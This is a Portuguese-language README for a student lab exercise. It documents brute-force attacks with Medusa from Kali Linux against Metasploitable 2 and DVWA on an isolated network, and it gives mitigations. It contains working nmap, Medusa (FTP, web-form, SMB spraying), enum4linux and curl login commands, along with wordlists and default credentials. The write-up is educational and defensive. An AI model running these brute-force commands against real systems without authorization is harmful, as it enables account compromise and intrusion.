# Brute Force com Medusa — Kali Linux + Metasploitable 2 + DVWA

Projeto prático desenvolvido para o desafio da DIO: simular ataques de força bruta em ambiente controlado e isolado, utilizando **Kali Linux** e **Medusa** contra alvos intencionalmente vulneráveis (**Metasploitable 2** e **DVWA**), documentando todo o processo — incluindo as dificuldades reais encontradas — e propondo medidas de mitigação.

> ⚠️ Laboratório executado 100% em rede *host-only* isolada (sem acesso à internet), com VMs criadas para fins educacionais. As técnicas aqui descritas nunca devem ser aplicadas contra sistemas sem autorização explícita.

## Sumário

- [Ambiente utilizado](#ambiente-utilizado)
- [Passo a passo: montagem do laboratório](#passo-a-passo-montagem-do-laboratório)
- [Reconhecimento (Nmap)](#reconhecimento-nmap)
- [Ataque 1 — Força bruta em FTP (sucesso)](#ataque-1--força-bruta-em-ftp-sucesso)
- [Ataque 2 — Formulário de login do DVWA (troubleshooting e validação manual)](#ataque-2--formulário-de-login-do-dvwa-troubleshooting-e-validação-manual)
- [Ataque 3 — SMB (não executado)](#ataque-3--smb-não-executado)
- [Mitigações recomendadas](#mitigações-recomendadas)
- [Aprendizados do projeto](#aprendizados-do-projeto)

## Ambiente utilizado

| Máquina | Papel | IP (rede host-only) |
| --- | --- | --- |
| Kali Linux 2026.3 | Atacante | `192.168.56.102` |
| Metasploitable 2 | Alvo | `192.168.56.101` |

- Virtualizador: **Oracle VirtualBox**
- Rede: **Adaptador Exclusivo do Hospedeiro** (Host-only), `192.168.56.0/24`, sem acesso à internet
- Ferramenta de ataque: **Medusa** (pré-instalado no Kali)
- Alvo web: **DVWA** (Damn Vulnerable Web Application) v1.0.7, já embutido no Metasploitable 2

## Passo a passo: montagem do laboratório

1. Instalação do **Oracle VirtualBox** no host.
2. Download e importação da VM oficial do **Kali Linux** (formato VirtualBox, `.7z` extraído para `.vbox` + `.vdi`).
3. Download do **Metasploitable 2** (formato VMware `.vmdk`), criação manual de uma nova VM no VirtualBox (tipo Linux/Ubuntu 64-bit) reaproveitando o disco `.vmdk` existente.
4. Criação de uma rede **Host-only** (`VirtualBox Host-Only Ethernet Adapter`, `192.168.56.1/24`) via Gerenciador de Rede do VirtualBox (**Arquivo → Ferramentas → Gerenciador de Rede**).
5. Configuração do adaptador de rede das duas VMs para **Placa Exclusiva do Hospedeiro**, usando essa rede.
6. Boot das duas VMs:
   - Metasploitable 2: login `msfadmin` / `msfadmin`.
   - Kali: ambiente gráfico padrão.
7. Confirmação dos IPs (`ifconfig` no Metasploitable, `ip a` no Kali) e teste de conectividade:

```bash
ping -c 4 192.168.56.101
```

**Resultado:** 0% de perda de pacotes — comunicação confirmada entre as VMs na rede isolada.

![Teste de conectividade via ping](images/01-ping-teste-conectividade.png)

### Problemas encontrados na montagem (e soluções)

- **Metasploitable não bootava** ("Could not read from the boot medium"): o disco `.vmdk` não estava anexado a nenhum controlador ao criar a VM manualmente. Resolvido anexando o disco na aba **Armazenamento → Controladora SATA → Adicionar Disco Rígido Existente**.
- **Bug de teclado no VirtualBox**: em alguns momentos o layout do teclado mudou sozinho (ex.: o caractere `&` sendo exibido como `δ`), causando falhas nos comandos digitados diretamente nas VMs. Corrigido com `setxkbmap us` dentro do Kali, e confirmando os bytes reais dos comandos com `xxd` antes de reexecutar.

## Reconhecimento (Nmap)

```bash
nmap -sV -p 21,22,139,445,80 192.168.56.101
```

**Resultado real obtido:**

```
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsFTPd 2.3.4
22/tcp  open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
80/tcp  open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
```

![Resultado do reconhecimento com Nmap](images/02-nmap-reconhecimento.png)

Todas as portas de interesse (FTP, HTTP/DVWA e SMB) confirmadas abertas antes de iniciar os ataques.

## Ataque 1 — Força bruta em FTP (sucesso)

### Wordlists utilizadas

`wordlists/users.txt`:
```
msfadmin
admin
root
user
```

`wordlists/passwords.txt`:
```
msfadmin
123456
password
admin
toor
```

### Comando executado

```bash
medusa -h 192.168.56.101 -U users.txt -P passwords.txt -M ftp | tee resultado_ftp.txt
```

### Resultado

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

![Credencial encontrada pelo Medusa no FTP](images/03-ftp-ataque-sucesso.png)

### Validação manual do acesso

```bash
ftp 192.168.56.101
# Name: msfadmin
# Password: msfadmin
# 230 Login successful.
```

![Login FTP validado manualmente](images/04-ftp-validacao-acesso.png)

**Conclusão**: a credencial padrão `msfadmin:msfadmin` do vsFTPd 2.3.4 foi quebrada por força bruta em poucos segundos, comprovando a ausência de qualquer política de bloqueio de tentativas no serviço FTP do Metasploitable 2.

## Ataque 2 — Formulário de login do DVWA (troubleshooting e validação manual)

### O que foi tentado

Configuramos o **DVWA Security Level** como *Low* e identificamos os campos do formulário de login inspecionando o HTML (`username`, `password`, `Login`, sem token CSRF nessa tela):

```bash
medusa -h 192.168.56.101 -U users.txt -P passwords.txt -M web-form \
  -m FORM:"/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed" \
  -T 10 | tee resultado_dvwa.txt
```

### Problema encontrado

O módulo `web-form` do Medusa (v2.3) apresentou um erro (`error code 404`) e interrompeu a varredura prematuramente nesta combinação específica de ambiente (Kali 2026.3 + Apache 2.2.8/PHP antigo do Metasploitable). Diversas variações foram testadas para contornar o problema:

- Troca do indicador de falha (`F=Login failed`) por indicador de sucesso (`S=index.php` / `S=Location: index.php`), já que o DVWA responde com um redirecionamento HTTP 302 em vez de um texto de erro na página.
- Confirmação, via `curl` e `xxd`, de que os parâmetros enviados (incluindo o caractere `&`) estavam corretos nos bytes da requisição.
- Execução em modo verboso (`-v 6`) e com uma única thread (`-T 1`) para isolar o comportamento.

Mesmo assim, o módulo `web-form` do Medusa não completou a varredura automatizada neste ambiente — um problema de compatibilidade da ferramenta, documentado aqui como parte do aprendizado (nem toda tentativa de automação funciona de primeira, e isolar a causa faz parte do processo de pentest).

### Prova de conceito manual (comprovando a vulnerabilidade)

Para comprovar que a vulnerabilidade existe de fato — login sem nenhuma proteção contra tentativas repetidas — validamos manualmente via `curl`, simulando exatamente o que o Medusa faria:

```bash
# Credencial incorreta
curl -i -d "username=msfadmin&password=msfadmin&Login=Login" http://192.168.56.101/dvwa/login.php
# → HTTP/1.1 302 Found | Location: login.php   (login FALHOU)

# Credencial correta (padrão conhecido do DVWA)
curl -i -d "username=admin&password=password&Login=Login" http://192.168.56.101/dvwa/login.php
# → HTTP/1.1 302 Found | Location: index.php   (login teve SUCESSO)
```

![Validação manual do login do DVWA via curl](images/05-dvwa-validacao-manual-curl.png)

![DVWA com Security Level Low confirmado](images/06-dvwa-security-low-confirmado.png)

**Conclusão**: o formulário de login do DVWA aceita credenciais padrão (`admin:password`) sem qualquer limite de tentativas, CAPTCHA ou bloqueio progressivo — a mesma vulnerabilidade que o ataque automatizado buscava comprovar foi confirmada manualmente, já que repetir a mesma requisição `curl` indefinidamente, sem nenhum tipo de bloqueio, é exatamente o que uma ferramenta de força bruta automatiza.

## Ataque 3 — SMB (não executado)

Por limitação de tempo neste ciclo do laboratório, o cenário de enumeração + password spraying em SMB (`enum4linux`, `smbclient`, `medusa -M smbnt`) não chegou a ser executado nas VMs. Os comandos estão documentados e prontos em `comandos/comandos-medusa.sh` para quem quiser reproduzir o passo a seguinte:

```bash
enum4linux -U 192.168.56.101
medusa -h 192.168.56.101 -U wordlists/users_smb.txt -p "123456" -M smbnt
```

Fica registrado como próximo passo natural do laboratório.

## Mitigações recomendadas

| Serviço | Vulnerabilidade explorada/identificada | Recomendação |
| --- | --- | --- |
| FTP | Credenciais fracas/padrão, sem bloqueio de tentativas (comprovado via brute force) | Desativar FTP sem TLS, trocar credenciais padrão, usar SFTP, limitar tentativas (fail2ban) e bloquear IP após N falhas |
| DVWA (Web) | Login aceita credenciais padrão sem rate limiting nem CAPTCHA (comprovado via requisições repetidas) | Implementar bloqueio progressivo de tentativas, CAPTCHA, autenticação multifator (MFA) e WAF |
| SMB | Serviço Samba exposto e versão antiga (identificado no reconhecimento, não explorado neste ciclo) | Desativar enumeração anônima (RestrictAnonymous), política de senha forte, bloqueio de conta após tentativas, atualizar a versão do Samba |

Recomendações gerais: política de senhas fortes e únicas, MFA sempre que possível, monitoramento/alerta de múltiplas falhas de login (SIEM) e segmentação de rede para serviços críticos.

## Aprendizados do projeto

- Configuração de um laboratório de pentest isolado do zero com VirtualBox (redes host-only, importação de VMs em formatos diferentes — VirtualBox nativo vs. VMware).
- Reconhecimento de serviços com Nmap antes de qualquer ataque.
- Uso prático do Medusa para força bruta em FTP, com sucesso total e validação manual do acesso obtido.
- Diagnóstico de problemas reais de ferramentas em campo: quando a automação (Medusa `web-form`) não se comporta como esperado, validar manualmente com `curl` para isolar se o problema é da ferramenta ou do alvo — uma habilidade tão importante quanto rodar o ataque em si.
- Leitura de respostas HTTP (redirecionamentos 302, cookies de sessão) para entender o comportamento real de uma aplicação vulnerável.
- Proposição de mitigações compatíveis com cada vulnerabilidade identificada.
